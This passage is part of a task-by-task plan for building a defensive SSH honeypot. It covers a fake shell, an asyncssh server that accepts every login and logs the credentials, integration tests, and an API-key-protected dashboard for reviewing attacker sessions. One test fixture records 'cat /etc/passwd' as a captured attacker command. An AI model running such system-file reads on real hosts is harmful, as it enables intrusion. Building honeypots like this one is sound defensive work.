            return f"{cmd}: (1) Could not resolve host: {host}", cmd

        if cmd == "sudo":
            return "sudo: This incident will be reported.", "sudo"

        if cmd in ("exit", "logout"):
            return "", cmd

        if cmd == "netstat":
            return (
                "Active Internet connections (only servers)\n"
                "Proto Recv-Q Send-Q Local Address   Foreign Address  State\n"
                "tcp        0      0 0.0.0.0:22      0.0.0.0:*        LISTEN\n"
                "tcp        0      0 0.0.0.0:80      0.0.0.0:*        LISTEN"
            ), "netstat"

        if cmd == "ifconfig" or cmd == "ip":
            return "eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500\n        inet 10.0.0.5  netmask 255.255.255.0", cmd

        return f"bash: {cmd}: command not found", None
```

- [ ] **Step 4: Run tests to verify they pass**

```
pytest tests/unit/test_shell.py -v
```
Expected: 17 passed

- [ ] **Step 5: Commit**

```bash
git add src/honeypot/shell.py tests/unit/test_shell.py
git commit -m "feat: add FakeShell command dispatcher"
```

---

## Task 9: SSH session (asyncssh wrapper)

**Files:**
- Create: `src/honeypot/session.py`

No unit test for this task — it's thin asyncssh glue. Covered by the integration test in Task 11.

- [ ] **Step 1: Implement**

```python
# src/honeypot/session.py
import asyncio
import sys
from datetime import datetime, timezone

import asyncssh

from src.logger.models import Command
from src.logger.writer import EventWriter
from .shell import FakeShell
from .filesystem import FakeFilesystem

_BANNER = (
    "Welcome to Ubuntu 22.04.3 LTS (GNU/Linux 5.15.0-91-generic x86_64)\r\n"
    "\r\n"
    " * Documentation:  https://help.ubuntu.com\r\n"
    "\r\n"
)


class FakeShellSession(asyncssh.SSHServerSession):
    def __init__(
        self,
        session_id: str,
        writer: EventWriter,
        filesystem: FakeFilesystem,
        src_ip: str,
    ) -> None:
        self._session_id = session_id
        self._writer = writer
        self._shell = FakeShell(filesystem)
        self._src_ip = src_ip
        self._chan: asyncssh.SSHServerChannel | None = None
        self._buf = ""

    def connection_made(self, chan: asyncssh.SSHServerChannel) -> None:
        self._chan = chan

    def shell_requested(self) -> bool:
        return True

    def session_started(self) -> None:
        assert self._chan is not None
        self._chan.write(_BANNER)
        self._chan.write(f"Last login: Mon Jan 15 03:22:11 2024 from {self._src_ip}\r\n")
        self._prompt()

    def _prompt(self) -> None:
        assert self._chan is not None
        self._chan.write(f"root@ubuntu-server:{self._shell._cwd}# ")

    def data_received(self, data: str, datatype: asyncssh.DataType) -> None:
        self._buf += data
        while "\n" in self._buf or "\r" in self._buf:
            for sep in ("\r\n", "\n", "\r"):
                if sep in self._buf:
                    line, self._buf = self._buf.split(sep, 1)
                    self._handle_line(line)
                    break

    def _handle_line(self, line: str) -> None:
        assert self._chan is not None
        try:
            response, matched = self._shell.handle(line)
            if response:
                self._chan.write(response.replace("\n", "\r\n") + "\r\n")
            now = datetime.now(timezone.utc).isoformat()
            asyncio.ensure_future(
                self._writer.write_command(Command(
                    id=None,
                    session_id=self._session_id,
                    timestamp=now,
                    raw_input=line,
                    matched_command=matched,
                    response_snippet=response[:200] if response else None,
                ))
            )
            if matched in ("exit", "logout"):
                self._chan.close()
                return
        except Exception as exc:
            print(f"[session] error handling line {line!r}: {exc}", file=sys.stderr)
        self._prompt()

    def connection_lost(self, exc: Exception | None) -> None:
        pass  # end_time updated by HoneypotServer.connection_lost
```

- [ ] **Step 2: Commit**

```bash
git add src/honeypot/session.py
git commit -m "feat: add FakeShellSession asyncssh wrapper"
```

---

## Task 10: SSH server entry point

**Files:**
- Create: `src/honeypot/server.py`

No standalone unit test — covered by integration test in Task 11.

- [ ] **Step 1: Implement**

```python
# src/honeypot/server.py
import asyncio
import sys
import uuid
from datetime import datetime, timezone
from pathlib import Path

import asyncssh

from src.logger.models import AuthAttempt, Session
from src.logger.writer import EventWriter
from .datagen import FakeDataGen
from .filesystem import FakeFilesystem
from .session import FakeShellSession

_HOST_KEY_PATH = Path("ssh_host_key")


class HoneypotServer(asyncssh.SSHServer):
    def __init__(self, writer: EventWriter, filesystem: FakeFilesystem) -> None:
        self._writer = writer
        self._filesystem = filesystem
        self._session_id = str(uuid.uuid4())
        self._src_ip = "unknown"

    def connection_made(self, conn: asyncssh.SSHServerConnection) -> None:
        peer = conn.get_extra_info("peername")
        self._src_ip = peer[0] if peer else "unknown"
        now = datetime.now(timezone.utc).isoformat()
        asyncio.ensure_future(
            self._writer.write_session(Session(
                id=self._session_id,
                src_ip=self._src_ip,
                start_time=now,
            ))
        )

    def begin_auth(self, username: str) -> bool:
        return True  # always require auth so credentials are captured

    def password_auth_requested(self, username: str, password: str) -> bool:
        now = datetime.now(timezone.utc).isoformat()
        asyncio.ensure_future(
            self._writer.write_auth_attempt(AuthAttempt(
                id=None,
                session_id=self._session_id,
                timestamp=now,
                username=username,
                password=password,
                src_ip=self._src_ip,
            ))
        )
        return True  # always accept

    def session_requested(self) -> FakeShellSession:
        return FakeShellSession(self._session_id, self._writer, self._filesystem, self._src_ip)

    def connection_lost(self, exc: Exception | None) -> None:
        now = datetime.now(timezone.utc).isoformat()
        asyncio.ensure_future(
            self._writer.close_session(self._session_id, now)
        )


async def run(host: str = "0.0.0.0", port: int = 2222, db_path: str = "honeypot.db") -> None:
    if not _HOST_KEY_PATH.exists():
        key = asyncssh.generate_private_key("ssh-rsa")
        _HOST_KEY_PATH.write_bytes(key.export_private_key())

    writer = EventWriter(db_path)
    filesystem = FakeFilesystem(FakeDataGen())

    await asyncssh.create_server(
        lambda: HoneypotServer(writer, filesystem),
        host=host,
        port=port,
        server_host_keys=[str(_HOST_KEY_PATH)],
    )
    print(f"[honeypot] listening on {host}:{port}")
    await asyncio.get_event_loop().create_future()  # run forever


if __name__ == "__main__":
    from src.config import DB_PATH, SSH_PORT
    asyncio.run(run(port=SSH_PORT, db_path=DB_PATH))
```

- [ ] **Step 2: Commit**

```bash
git add src/honeypot/server.py
git commit -m "feat: add HoneypotServer asyncssh entry point"
```

---

## Task 11: Honeypot integration test

**Files:**
- Create: `tests/integration/test_honeypot.py`

- [ ] **Step 1: Write the test**

```python
# tests/integration/test_honeypot.py
import asyncio
import sqlite3
import pytest
import asyncssh
from src.logger.writer import EventWriter
from src.honeypot.filesystem import FakeFilesystem
from src.honeypot.datagen import FakeDataGen
from src.honeypot.server import HoneypotServer


@pytest.fixture
async def honeypot(tmp_path):
    db_path = str(tmp_path / "test.db")
    writer = EventWriter(db_path)
    filesystem = FakeFilesystem(FakeDataGen())
    host_key = asyncssh.generate_private_key("ssh-rsa")

    server = await asyncssh.create_server(
        lambda: HoneypotServer(writer, filesystem),
        host="127.0.0.1",
        port=0,
        server_host_keys=[host_key],
    )
    port = server.sockets[0].getsockname()[1]
    yield port, db_path
    server.close()
    await server.wait_closed()


async def test_session_written_on_connect(honeypot):
    port, db_path = honeypot
    conn = await asyncssh.connect(
        "127.0.0.1", port,
        username="root", password="toor",
        known_hosts=None,
    )
    await asyncio.sleep(0.15)
    conn.close()
    await asyncio.sleep(0.1)

    db = sqlite3.connect(db_path)
    count = db.execute("SELECT COUNT(*) FROM sessions").fetchone()[0]
    assert count == 1


async def test_auth_attempt_logged(honeypot):
    port, db_path = honeypot
    conn = await asyncssh.connect(
        "127.0.0.1", port,
        username="admin", password="hunter2",
        known_hosts=None,
    )
    await asyncio.sleep(0.15)
    conn.close()
    await asyncio.sleep(0.1)

    db = sqlite3.connect(db_path)
    row = db.execute("SELECT username, password FROM auth_attempts").fetchone()
    assert row == ("admin", "hunter2")


async def test_session_end_time_set_on_disconnect(honeypot):
    port, db_path = honeypot
    conn = await asyncssh.connect(
        "127.0.0.1", port,
        username="root", password="pass",
        known_hosts=None,
    )
    await asyncio.sleep(0.15)
    conn.close()
    await asyncio.sleep(0.2)

    db = sqlite3.connect(db_path)
    row = db.execute("SELECT end_time FROM sessions").fetchone()
    assert row[0] is not None


async def test_command_logged_via_shell(honeypot):
    port, db_path = honeypot

    async with asyncssh.connect(
        "127.0.0.1", port,
        username="root", password="pass",
        known_hosts=None,
    ) as conn:
        async with conn.create_process("", term_type="vt100") as process:
            # Wait for prompt
            await asyncio.sleep(0.2)
            process.stdin.write("whoami\n")
            await asyncio.sleep(0.2)

    await asyncio.sleep(0.2)

    db = sqlite3.connect(db_path)
    row = db.execute("SELECT raw_input FROM commands WHERE raw_input='whoami'").fetchone()
    assert row is not None
```

- [ ] **Step 2: Run the integration tests**

```
pytest tests/integration/test_honeypot.py -v
```
Expected: 4 passed (tests may take a few seconds due to network I/O)

- [ ] **Step 3: Commit**

```bash
git add tests/integration/test_honeypot.py
git commit -m "test: add honeypot SSH integration tests"
```

---

## Task 12: Dashboard deps and health router

**Files:**
- Create: `src/dashboard/deps.py`
- Create: `src/dashboard/routers/health.py`

- [ ] **Step 1: Implement deps**

```python
# src/dashboard/deps.py
from functools import lru_cache
from src.logger.reader import EventReader


@lru_cache(maxsize=1)
def get_reader(db_path: str) -> EventReader:
    return EventReader(db_path)
```

- [ ] **Step 2: Implement health router**

```python
# src/dashboard/routers/health.py
from fastapi import APIRouter

router = APIRouter(tags=["health"])


@router.get("/health")
def health() -> dict:
    return {"status": "ok"}
```

- [ ] **Step 3: Commit**

```bash
git add src/dashboard/deps.py src/dashboard/routers/health.py
git commit -m "feat: add dashboard deps and health router"
```

---

## Task 13: Dashboard sessions router

**Files:**
- Create: `src/dashboard/routers/sessions.py`

- [ ] **Step 1: Implement**

```python
# src/dashboard/routers/sessions.py
import dataclasses
from fastapi import APIRouter, Depends, HTTPException
from src.logger.reader import EventReader


def router(reader: EventReader) -> APIRouter:
    r = APIRouter(prefix="/sessions", tags=["sessions"])

    @r.get("/")
    def list_sessions(limit: int = 100, offset: int = 0) -> list[dict]:
        return [dataclasses.asdict(s) for s in reader.get_sessions(limit=limit, offset=offset)]

    @r.get("/stats")
    def attacker_stats() -> list[dict]:
        return reader.get_attacker_stats()

    @r.get("/{session_id}")
    def get_session(session_id: str) -> dict:
        session = reader.get_session(session_id)
        if session is None:
            raise HTTPException(status_code=404, detail="Session not found")
        return {
            "session": dataclasses.asdict(session),
            "auth_attempts": [dataclasses.asdict(a) for a in reader.get_auth_attempts(session_id)],
            "commands": [dataclasses.asdict(c) for c in reader.get_commands(session_id)],
        }

    return r
```

- [ ] **Step 2: Commit**

```bash
git add src/dashboard/routers/sessions.py
git commit -m "feat: add sessions router"
```

---

## Task 14: Dashboard commands router

**Files:**
- Create: `src/dashboard/routers/commands.py`

- [ ] **Step 1: Implement**

```python
# src/dashboard/routers/commands.py
import dataclasses
from fastapi import APIRouter
from src.logger.reader import EventReader


def router(reader: EventReader) -> APIRouter:
    r = APIRouter(prefix="/commands", tags=["commands"])

    @r.get("/top")
    def top_commands(limit: int = 20) -> list[dict]:
        return reader.get_top_commands(limit=limit)

    @r.get("/{session_id}")
    def session_commands(session_id: str) -> list[dict]:
        return [dataclasses.asdict(c) for c in reader.get_commands(session_id)]

    return r
```

- [ ] **Step 2: Commit**

```bash
git add src/dashboard/routers/commands.py
git commit -m "feat: add commands router"
```

---

## Task 15: Dashboard main app and integration test

**Files:**
- Create: `src/dashboard/main.py`
- Create: `tests/integration/test_dashboard.py`

- [ ] **Step 1: Write the failing integration test**

```python
# tests/integration/test_dashboard.py
import sqlite3
import pytest
import httpx
from fastapi.testclient import TestClient
from src.logger.db import connect
from src.dashboard import main as dashboard_main


@pytest.fixture
def app_client(tmp_path, monkeypatch):
    db_path = str(tmp_path / "test.db")
    conn = connect(db_path)
    conn.execute("INSERT INTO sessions VALUES ('s1','10.0.0.1','2024-01-01T00:00:00+00:00','2024-01-01T01:00:00+00:00')")
    conn.execute("INSERT INTO auth_attempts VALUES (NULL,'s1','2024-01-01T00:00:01+00:00','root','toor','10.0.0.1')")
    conn.execute("INSERT INTO commands VALUES (NULL,'s1','2024-01-01T00:00:05+00:00','ls -la','ls','etc  home  var')")
    conn.execute("INSERT INTO commands VALUES (NULL,'s1','2024-01-01T00:00:06+00:00','cat /etc/passwd','cat','root:x:0:0')")
    conn.commit()

    monkeypatch.setenv("API_KEY", "test-api-key")
    monkeypatch.setenv("DB_PATH", db_path)

    app = dashboard_main.create_app(db_path=db_path, api_key="test-api-key")
    return TestClient(app)


def test_health_no_auth(app_client):
    resp = app_client.get("/health")
    assert resp.status_code == 200
    assert resp.json() == {"status": "ok"}


def test_missing_api_key_returns_401(app_client):
    resp = app_client.get("/sessions/")
    assert resp.status_code == 401


def test_wrong_api_key_returns_401(app_client):
    resp = app_client.get("/sessions/", headers={"X-API-Key": "wrong"})
    assert resp.status_code == 401


def test_list_sessions(app_client):
    resp = app_client.get("/sessions/", headers={"X-API-Key": "test-api-key"})
    assert resp.status_code == 200
    data = resp.json()
    assert len(data) == 1
    assert data[0]["id"] == "s1"


def test_get_session_detail(app_client):
    resp = app_client.get("/sessions/s1", headers={"X-API-Key": "test-api-key"})
    assert resp.status_code == 200
    data = resp.json()
    assert data["session"]["src_ip"] == "10.0.0.1"
    assert len(data["auth_attempts"]) == 1
    assert len(data["commands"]) == 2


def test_get_session_not_found(app_client):
    resp = app_client.get("/sessions/nonexistent", headers={"X-API-Key": "test-api-key"})
    assert resp.status_code == 404


def test_attacker_stats(app_client):
    resp = app_client.get("/sessions/stats", headers={"X-API-Key": "test-api-key"})
    assert resp.status_code == 200
    data = resp.json()
    assert len(data) == 1
    assert data[0]["src_ip"] == "10.0.0.1"


def test_top_commands(app_client):
    resp = app_client.get("/commands/top", headers={"X-API-Key": "test-api-key"})
    assert resp.status_code == 200
    data = resp.json()
    assert len(data) >= 1


def test_session_commands(app_client):
    resp = app_client.get("/commands/s1", headers={"X-API-Key": "test-api-key"})
    assert resp.status_code == 200
    data = resp.json()
    assert len(data) == 2
    assert data[0]["raw_input"] == "ls -la"
```

- [ ] **Step 2: Run test to verify it fails**

```
pytest tests/integration/test_dashboard.py -v
```
Expected: FAIL — `ModuleNotFoundError` or `ImportError: cannot import name 'create_app'`

- [ ] **Step 3: Implement dashboard main**

```python
# src/dashboard/main.py
import uvicorn
from fastapi import FastAPI, HTTPException, Request
from fastapi.responses import JSONResponse

from src.logger.reader import EventReader
from .routers import health
from .routers import sessions as sessions_router
from .routers import commands as commands_router


def create_app(db_path: str, api_key: str) -> FastAPI:
    app = FastAPI(title="Honeypot Dashboard", docs_url=None, redoc_url=None)
    reader = EventReader(db_path)

    @app.middleware("http")
    async def api_key_middleware(request: Request, call_next):
        if request.url.path == "/health":
            return await call_next(request)
        key = request.headers.get("X-API-Key")
        if key != api_key:
            return JSONResponse(status_code=401, content={"detail": "Invalid API key"})
        return await call_next(request)

    app.include_router(health.router)
    app.include_router(sessions_router.router(reader))
    app.include_router(commands_router.router(reader))

    return app


if __name__ == "__main__":
    from src.config import API_KEY, DB_PATH, DASHBOARD_HOST, DASHBOARD_PORT
    app = create_app(db_path=DB_PATH, api_key=API_KEY)
    uvicorn.run(app, host=DASHBOARD_HOST, port=DASHBOARD_PORT)
```

- [ ] **Step 4: Run integration tests to verify they pass**

```
pytest tests/integration/test_dashboard.py -v
```
Expected: 9 passed

- [ ] **Step 5: Run full test suite**

```
pytest -v
```
Expected: All tests pass (unit + integration)

- [ ] **Step 6: Commit**

```bash
git add src/dashboard/main.py tests/integration/test_dashboard.py
git commit -m "feat: add FastAPI dashboard with API key middleware and all routers"
```

---

## Final verification

- [ ] **Run full test suite one last time**

```
pytest -v --tb=short
```
Expected: All tests pass.

- [ ] **Verify honeypot process starts**

```
API_KEY=test DB_PATH=dev.db python -m src.honeypot.server
```
Expected: `[honeypot] listening on 0.0.0.0:2222`

- [ ] **Verify dashboard process starts**

```
API_KEY=test DB_PATH=dev.db python src/dashboard/main.py
```
Expected: uvicorn starts on 127.0.0.1:8000

- [ ] **Final commit tag**

```bash
git tag v0.1.0
```
